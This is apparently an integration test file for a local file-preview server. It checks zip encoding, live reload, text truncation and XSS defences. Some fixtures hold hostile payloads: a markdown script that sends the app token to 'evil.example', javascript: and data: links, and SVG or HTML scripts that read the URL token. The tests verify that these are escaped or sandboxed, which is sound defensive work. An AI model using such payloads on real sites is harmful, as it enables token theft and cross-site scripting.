// Integration tests for ~/pi-peek/server.ts — each test spawns the real server
// against a fresh temp dir and asserts HTTP behavior. Bugs 1-6 + SIGHUP cleanup.
import { test, expect, beforeAll, afterAll } from "bun:test";
import { spawn } from "bun";
import { join } from "node:path";
import { mkdtempSync, writeFileSync, mkdirSync, utimesSync, rmSync, readFileSync, statSync } from "node:fs";
import { tmpdir } from "node:os";
import * as XLSX from "xlsx";

const PEEK_HOME = join(import.meta.dir, "..");
const SERVER = join(PEEK_HOME, "server.ts");
const STATE = join(PEEK_HOME, "state.json");

type Srv = { port: number; token: string; pid: number; dir: string; proc: any };

async function startServer(dir: string): Promise<Srv> {
  try { rmSync(STATE); } catch {}
  const proc = spawn({ cmd: ["bun", "run", SERVER, dir, "--port", "0"], cwd: PEEK_HOME, stdout: "ignore", stderr: "ignore" });
  for (let i = 0; i < 100; i++) {
    await Bun.sleep(50);
    try {
      const s = JSON.parse(readFileSync(STATE, "utf8"));
      if (s.pid === proc.pid) return { ...s, proc };
    } catch {}
  }
  throw new Error("server did not start");
}

function stopServer(s: Srv) {
  try { process.kill(s.pid, "SIGTERM"); } catch {}
}

const root = mkdtempSync(join(tmpdir(), "peek-srv-"));
let srv: Srv;
const base = (p: string) => `http://127.0.0.1:${srv.port}${p}${p.includes("?") ? "&" : "?"}t=${srv.token}`;

beforeAll(async () => {
  srv = await startServer(root);
});

afterAll(() => {
  stopServer(srv);
  try { rmSync(root, { recursive: true }); } catch {}
});

// ---- bug 1: browse mislabels extensionless files in subdirs as "bin" ----
test("bug1: browse labels extensionless text file in subdir as text", async () => {
  mkdirSync(join(root, "sub"), { recursive: true });
  writeFileSync(join(root, "sub", "Makefile"), "all:\n\techo hi\n");
  const html = await (await fetch(base("/browse/sub"))).text();
  const row = html.match(/<tr><td>([^<]*)<\/td><td><a href="[^"]*">Makefile/);
  expect(row).not.toBeNull();
  expect(row![1]).toBe("text"); // currently "bin"
});

// ---- bug 2: rendered markdown passes raw HTML/JS through (same-origin token theft) ----
test("bug2: rendered md escapes raw html script and javascript: links", async () => {
  writeFileSync(join(root, "evil.md"), '# E\n\n<script>window.pwned=1;fetch("http://evil.example/?t="+new URLSearchParams(location.search).get("t"))</script>\n\n[j](javascript:alert(1))\n\n[k](data:text/html,<script>2</script>)\n');
  const html = await (await fetch(base("/view/evil.md"))).text();
  expect(html).not.toContain("<script>window.pwned"); // raw payload must not ship as live JS
  expect(html).toContain("&lt;script&gt;window.pwned");
  expect(html).not.toMatch(/href="javascript:/i);
  expect(html).not.toMatch(/href="data:text\/html/i);
  // raw toggle must actually work (q("raw=1") used to spread into ?0=r&1=a&2=w...)
  const rawUrl = /href="(\/view\/evil\.md\?[^"]*raw=1[^"]*)"/.exec(html)?.[1];
  expect(rawUrl).toBeTruthy();
  const rawHtml = await (await fetch(base(rawUrl!))).text();
  expect(rawHtml).toContain("<pre>"); // raw view
  expect(rawHtml).not.toContain('class="md"'); // not the rendered view
});

// ---- bug 3: zip 500s on pre-1980 mtime (negative DOS date) ----
test("bug3: zip works for file with 1970 mtime", async () => {
  writeFileSync(join(root, "old.md"), "ancient\n");
  const t = new Date("1970-01-02T03:04:05Z");
  utimesSync(join(root, "old.md"), t, t);
  const r = await fetch(base("/zip/old.md"));
  expect(r.status).toBe(200); // currently 500
  const buf = new Uint8Array(await r.arrayBuffer());
  const f = join(root, "old.zip");
  await Bun.write(f, buf);
  const check = Bun.spawnSync(["unzip", "-t", f]);
  expect(check.exitCode).toBe(0);
});

// ---- bug 4: zip includes .git/node_modules that the index scan skips ----
test("bug4: root zip excludes .git and node_modules", async () => {
  mkdirSync(join(root, ".git", "objects"), { recursive: true });
  writeFileSync(join(root, ".git", "HEAD"), "ref: x\n");
  mkdirSync(join(root, "node_modules", "pkg"), { recursive: true });
  writeFileSync(join(root, "node_modules", "pkg", "index.js"), "x");
  writeFileSync(join(root, "keep.txt"), "keep me\n");
  const r = await fetch(base("/zip/"));
  expect(r.status).toBe(200);
  const f = join(root, "root.zip");
  await Bun.write(f, new Uint8Array(await r.arrayBuffer()));
  const listing = Bun.spawnSync(["unzip", "-l", f]).stdout.toString();
  expect(listing).toContain("keep.txt");
  expect(listing).not.toContain(".git/");
  expect(listing).not.toContain("node_modules/");
});

// ---- bug 5: SSE reload storm on registry.json / .git writes ----
test("bug5: sse ignores registry.json and .git writes but fires on real files", async () => {
  // NOTE: bun's fetch client drops 2nd+ SSE chunks; curl is the reliable consumer
  // log lives OUTSIDE the served root or curl's own writes retrigger the watcher
  const log = join(tmpdir(), `peek-sse-${Date.now()}.log`);
  const curl = spawn({ cmd: ["sh", "-c", `curl -sN --max-time 10 '${base("/events")}' > ${log}`], stdout: "ignore", stderr: "ignore" });
  await Bun.sleep(700); // connect + hello

  writeFileSync(join(root, "registry.json"), '{"x":1}');
  await Bun.sleep(1300);
  expect(readFileSync(log, "utf8")).not.toContain("change"); // currently fires -> reload storm

  writeFileSync(join(root, "real-artifact.txt"), "hi");
  await Bun.sleep(1500);
  const content = readFileSync(log, "utf8");
  expect(content).toContain("event: change");
  curl.kill();
});

// ---- bug 6: TEXT_CAP truncation cuts mid-UTF-8 -> mojibake ----
test("bug6: truncated text view has no replacement chars at the cut", async () => {
  // "éa" = 3 bytes; 10485762 bytes > 10 MB cap, and 10485760 % 3 == 1,
  // so a naive slice lands on the lone lead byte of a 2-byte char
  writeFileSync(join(root, "big.md"), "éa".repeat(3495254));
  const html = await (await fetch(base("/view/big.md"))).text();
  expect(html).toContain("[truncated");
  expect(html).not.toContain("\uFFFD"); // currently contains it
});

// ---- minor: SIGHUP (tmux kill / hangup) leaves stale state.json ----
test("minor: SIGHUP removes state.json", async () => {
  const s2 = await startServer(root);
  expect(JSON.parse(readFileSync(STATE, "utf8")).pid).toBe(s2.pid);
  process.kill(s2.pid, "SIGHUP");
  for (let i = 0; i < 40; i++) {
    await Bun.sleep(50);
    try { readFileSync(STATE, "utf8"); } catch { return; } // gone = pass
  }
  throw new Error("state.json survived SIGHUP");
});

// ---- bug 12: malformed percent-encoding in path -> unhandled URIError 500 ----
test("bug12: malformed percent-encoding in path is a clean 4xx", async () => {
  // the SIGHUP test above re-rooted/killed the shared server; bring a fresh one up
  srv = await startServer(root);
  const r1 = await fetch(base("/view/%zz"));
  expect(r1.status).toBe(400); // currently 500 (Bun error page)
  const r2 = await fetch(`http://127.0.0.1:${srv.port}/browse/%E0%A4%A?t=${srv.token}`);
  expect(r2.status).toBe(400); // truncated UTF-8 seq, same throw
  // server still healthy afterwards
  expect((await fetch(base("/"))).status).toBe(200);
});

// ---- bug 13: /embed on the app origin: same-origin JS reads the token from location.search ----
test("bug13: embed assets served from a separate origin without the app token", async () => {
  writeFileSync(join(root, "e.svg"), '<svg xmlns="http://www.w3.org/2000/svg"><script>document.documentElement.textContent=location.search</script></svg>');
  writeFileSync(join(root, "e.html"), "<html><body><script>parent.document.title=location.search</script></body></html>");
  const html = await (await fetch(base("/view/e.html"))).text();
  const m = /<iframe[^>]+src="([^"]+)"/.exec(html);
  expect(m).not.toBeNull();
  const src = new URL(m![1]);
  // separate origin from the app (different port) so same-origin scripts can't touch it
  expect(src.port).not.toBe(String(srv.port)); // currently identical
  // token must not leak into the embed origin's URLs
  expect(src.search).toBe(""); // currently ?t=<token>
  // the embed URL works without the app token, since it has one of its own
  expect((await fetch(src.href)).status).toBe(200);
  expect((await fetch(src.href)).headers.get("content-security-policy")).toBe("sandbox allow-scripts");
  // guessing the path isn't enough, and hidden files aren't there even with the token
  writeFileSync(join(root, ".secret"), "s");
  expect((await fetch(`${src.origin}/embed/e.html`)).status).toBe(404);
  expect((await fetch(src.href.replace("e.html", ".secret"))).status).toBe(404);
  // the old same-origin embed route must be gone
  expect((await fetch(base("/embed/e.html"))).status).toBe(404);
});

// ---- bug 14: zip DOS date month encoded <<4 instead of <<5 -> every timestamp lies ----
test("bug14: zip stores correct DOS date (month, day, time)", async () => {
  mkdirSync(join(root, "dt"), { recursive: true });
  writeFileSync(join(root, "dt", "jan.txt"), "x");
  // fixed epoch: 2026-01-15T09:30:00Z; utimesSync takes seconds
  utimesSync(join(root, "dt", "jan.txt"), Date.UTC(2026, 0, 15, 9, 30, 0) / 1000, Date.UTC(2026, 0, 15, 9, 30, 0) / 1000);
  // bun test runs with TZ=UTC while spawned servers inherit the system TZ; pin one
  // so the expected fields below are deterministic
  try { rmSync(STATE); } catch {}
  const proc = spawn({ cmd: ["bun", "run", SERVER, root, "--port", "0"], cwd: PEEK_HOME, stdout: "ignore", stderr: "ignore", env: { ...process.env, TZ: "UTC" } });
  let s3: any;
  for (let i = 0; i < 100 && !s3; i++) {
    await Bun.sleep(50);
    try { const s = JSON.parse(readFileSync(STATE, "utf8")); if (s.pid === proc.pid) s3 = s; } catch {}
  }
  expect(s3).toBeTruthy();
  const buf = new Uint8Array(await (await fetch(`http://127.0.0.1:${s3.port}/zip/dt?t=${s3.token}`)).arrayBuffer());
  const dv = new DataView(buf.buffer, buf.byteOffset, buf.byteLength);
  let off = -1;
  for (let i = 0; i + 46 <= buf.length; i++) {
    if (dv.getUint32(i, true) === 0x02014b50) {
      const nameLen = dv.getUint16(i + 28, true);
      const name = Buffer.from(buf.slice(i + 46, i + 46 + nameLen)).toString("utf8");
      if (name.endsWith("jan.txt")) { off = i; break; }
    }
  }
  expect(off).toBeGreaterThan(0);
  const date = dv.getUint16(off + 14, true);
  const time = dv.getUint16(off + 12, true);
  expect(date & 0x1f).toBe(15);              // day (<<4 leak: Jan 15 decoded as 31)
  expect((date >> 5) & 0xf).toBe(1);         // month = January (<<4: decoded as 0)
  expect(((date >> 9) & 0x7f) + 1980).toBe(2026);
  expect(time >> 11).toBe(9);                // hour
  expect((time >> 5) & 0x3f).toBe(30);       // minute
  stopServer(s3);
  srv = await startServer(root); // restore the shared server for later tests
});

// ---- bug 15: zip never sets UTF-8 filename flag -> non-ASCII names mojibake (cp437) ----
test("bug15: zip sets UTF-8 flag (bit 11) for non-ASCII names", async () => {
  mkdirSync(join(root, "ünï"), { recursive: true });
  writeFileSync(join(root, "ünï", "fïlé.txt"), "x");
  const buf = new Uint8Array(await (await fetch(base("/zip/ünï"))).arrayBuffer());
  const dv = new DataView(buf.buffer, buf.byteOffset, buf.byteLength);
  let locals = 0, centrals = 0;
  for (let i = 0; i + 4 <= buf.length; i++) {
    if (dv.getUint32(i, true) === 0x04034b50) {
      expect(dv.getUint16(i + 6, true) & 0x800).toBe(0x800); // local flags: UTF-8 bit set (currently 0)
      locals++;
    }
    if (dv.getUint32(i, true) === 0x02014b50) {
      expect(dv.getUint16(i + 8, true) & 0x800).toBe(0x800); // central flags: UTF-8 bit set
      centrals++;
    }
  }
  expect(locals).toBeGreaterThan(0);
  expect(centrals).toBe(locals);
});

// ---- bug 16: session view 500s on non-string custom_message content ----
test("bug16: session view survives non-string custom_message content", async () => {
  const sd = join(process.env.HOME ?? "~", ".pi", "agent", "sessions", "--peek-test--");
  mkdirSync(sd, { recursive: true });
  writeFileSync(
    join(sd, "z.jsonl"),
    '{"type":"custom_message","content":{"nested":"obj"}}\n' +
    '{"type":"custom_message","content":"fine"}\n' +
    '{"message":{"role":"user","content":"hello"}}\n',
  );
  const r = await fetch(base("/sessions/--peek-test--/z.jsonl"));
  expect(r.status).toBe(200); // currently 500: esc(object) throws
  const html = await r.text();
  expect(html).toContain("fine");
  expect(html).toContain("nested"); // object content rendered as JSON, not a crash
  rmSync(sd, { recursive: true, force: true });
});

test("spreadsheet links can't run code on the app's origin", async () => {
  const ws = XLSX.utils.aoa_to_sheet([["click"]]);
  ws.A1.l = { Target: "javascript:alert(1)" };
  const wb = XLSX.utils.book_new();
  XLSX.utils.book_append_sheet(wb, ws, "s");
  writeFileSync(join(root, "links.xlsx"), XLSX.write(wb, { type: "buffer", bookType: "xlsx" }));
  const r = await fetch(base("/view/links.xlsx"));
  const html = await r.text();
  expect(html).toContain("click");
  expect(html).not.toContain("javascript:");
  // the policy covers what isn't cleaned, like links in Word files
  const nonce = /script-src 'nonce-([^']+)'/.exec(r.headers.get("content-security-policy") ?? "")?.[1];
  expect(nonce).toBeTruthy();
  expect(r.headers.get("content-security-policy")).not.toContain("script-src 'unsafe-inline'");
  expect(html).toContain(`<script nonce="${nonce}">`); // live refresh still runs
});
